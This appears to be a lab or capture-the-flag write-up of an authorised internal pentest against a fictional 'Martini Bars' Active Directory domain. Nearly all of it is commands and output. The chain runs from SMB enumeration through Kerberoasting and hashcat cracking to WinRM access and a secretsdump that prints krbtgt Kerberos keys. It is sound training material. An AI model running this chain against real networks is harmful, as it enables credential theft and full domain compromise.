### Objective

An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.
### Take Action

```sh
nmap -sCV -oA nmap_output -Pn 10.1.96.178
```

![](Screenshot%202026-12-02%20at%2021.26.30.png)

```sh
smbclient -L \\\\martini.bars\\notes -U guest
```

![](Screenshot%202026-12-02%20at%2021.31.12.png)

```sh
smbclient \\\\martini.bars\\notes
```

![](Screenshot%202026-12-02%20at%2021.31.30.png)

![](Screenshot%202026-12-02%20at%2021.31.56.png)

```sh
nxc smb DC01.DRY.MARTINI.BARS -u 'mprice' -p '*martini*' --users
```

![](Screenshot%202026-12-02%20at%2021.44.55.png)

```sh
impacket-GetUserSPNs -request-user athena_svc -outputfile hash.krb -dc-host DC01.DRY.MARTINI.BARS -k -no-pass DRY.MARTINI.BARS/mprice
```

![](Screenshot%202026-12-03%20at%2021.47.57.png)

```sh
hashcat -m 13100 hash.krb /usr/share/wordlists/rockyou.txt
```

![](Screenshot%202026-12-03%20at%2021.48.53.png)

```sh
nxc winrm DC01.DRY.MARTINI.BARS -u 'athena_svc' -p '1dirtymartini'
```

![](Screenshot%202026-12-03%20at%2021.51.26.png)

```sh
getTGT.py DRY.MARTINI.BARS/athena.t0:'1dirtymartini'
Impacket v0.14.0.dev0+20261202.20803.80e06f07 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in athena.t0.ccache

export KRB5CCNAME=athena.t0.ccache
```

```sh
secretsdump.py 'athena_svc'@DC01.DRY.MARTINI.BARS -k -no-pass -just-dc-user krbtgt
```

```sh
secretsdump.py 'athena.t0'@DC01.DRY.MARTINI.BARS -k -no-pass -just-dc-user krbtgt
Impacket v0.14.0.dev0+20261202.20803.80e06f07 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<REDACTED>
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
krbtgt:aes128-cts-hmac-sha1-96:bfb79c68ae71254e572fd65dd34f5b5c
krbtgt:0x17:22ebc290e67668629c8d0812662a9c51
[*] Cleaning up...
```
